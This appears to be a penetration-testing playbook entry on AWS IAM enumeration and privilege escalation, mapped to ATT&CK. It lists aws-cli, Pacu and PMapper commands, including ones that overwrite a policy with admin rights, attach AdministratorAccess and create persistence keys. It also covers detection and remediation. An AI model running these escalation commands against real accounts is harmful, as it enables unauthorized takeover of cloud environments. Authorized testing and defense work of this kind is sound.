---
id: CLOUD-AWS-IAM-ENUM-PRIVESC
title: "AWS IAM Enumeration & Privilege Escalation"
category: cloud
attack: ["T1087.004", "T1069.003", "T1526", "T1098.001", "T1098.003"]
platforms: ["cloud"]
tags: ["aws", "iam", "privesc", "enumeration"]
tools: ["aws-cli", "pacu", "enumerate-iam", "pmapper", "cloudfox"]
risk: high
---
# AWS IAM Enumeration & Privilege Escalation

> **ATT&CK:** T1087.004, T1069.003, T1526, T1098.001, T1098.003 · **Category:** Cloud · **Platforms:** cloud · **OPSEC risk:** high

## Overview

Once you hold any set of AWS credentials (access keys, an SSO session, or an assumed role), the first move on an engagement is to map exactly what the principal can do, then look for a misconfigured permission that lets you reach administrator. IAM privesc almost always comes from over-permissive policies (iam:CreatePolicyVersion, iam:AttachUserPolicy, iam:PutUserPolicy, iam:CreateAccessKey, iam:PassRole + a service that runs code, sts:AssumeRole into a stronger role). Tools like Pacu and PMapper automate finding these paths across a large account.

## Commands

```bash
# Confirm which principal your credentials map to (account ID + ARN)
aws sts get-caller-identity
# Dump all users/groups/roles/policies in one call (needs iam:GetAccountAuthorizationDetails)
aws iam get-account-authorization-details --output json > iam.json
# Brute-force which API calls the keys can make when you lack iam:List* (andresriancho/enumerate-iam)
python3 enumerate-iam.py --access-key <ACCESS_KEY> --secret-key <SECRET_KEY> --session-token <TOKEN>
# Enumerate effective permissions and auto-detect privesc paths
pacu  # then: set_keys; run iam__enum_permissions; run iam__privesc_scan
# Principal Mapper builds an IAM graph and lists every principal that can escalate
pmapper --profile <PROFILE> graph create && pmapper --profile <PROFILE> query "preset privesc *"
# Privesc via iam:CreatePolicyVersion by overwriting an attached managed policy with admin perms
aws iam create-policy-version --policy-arn <POLICY_ARN> --policy-document file://admin.json --set-as-default
# Direct privesc when the principal holds iam:AttachUserPolicy
aws iam attach-user-policy --user-name <USER> --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
# Mint a second long-lived access key for a user you can manipulate (iam:CreateAccessKey) for privesc/persistence
aws iam create-access-key --user-name <USER>
```

## Detection & OPSEC

Every one of these calls is a CloudTrail management event (eventSource iam.amazonaws.com / sts.amazonaws.com) carrying the full userIdentity and sourceIPAddress. enumerate-iam and Pacu's permission brute-force generate a burst of hundreds of AccessDenied errorCode events in seconds — one of the loudest signals in AWS and a classic detection (many AccessDenied from one principal in a short window). GuardDuty fires findings such as Discovery:IAMUser/AnomalousBehavior and PrivilegeEscalation:IAMUser/AnomalousBehavior; CreatePolicyVersion/AttachUserPolicy/PutUserPolicy touching AdministratorAccess and an out-of-pattern CreateAccessKey are extremely high-signal and commonly wired to EventBridge alerts. This is noisy — treat it as high risk and expect it to be caught in a monitored account.

## Remediation

Enforce least privilege and remove dangerous actions (iam:CreatePolicyVersion, iam:Attach*/Put*Policy, iam:CreateAccessKey on other users, iam:PassRole, iam:UpdateAssumeRolePolicy, sts:AssumeRole) from non-admin principals; constrain iam:PassRole with a Resource list. Apply IAM permission boundaries and org-wide SCPs so even a compromised admin-capable principal is capped. Prefer short-lived roles / IAM Identity Center over long-lived access keys and rotate keys regularly. Enable a multi-region, org-level CloudTrail plus GuardDuty, run IAM Access Analyzer, and alert via EventBridge on IAM policy mutations, new access keys, and on spikes of AccessDenied per principal.

## References

- https://attack.mitre.org/techniques/T1098/
- https://cloud.hacktricks.wiki/en/pentesting-cloud/aws-security/aws-privilege-escalation/index.html
- https://github.com/RhinoSecurityLabs/pacu

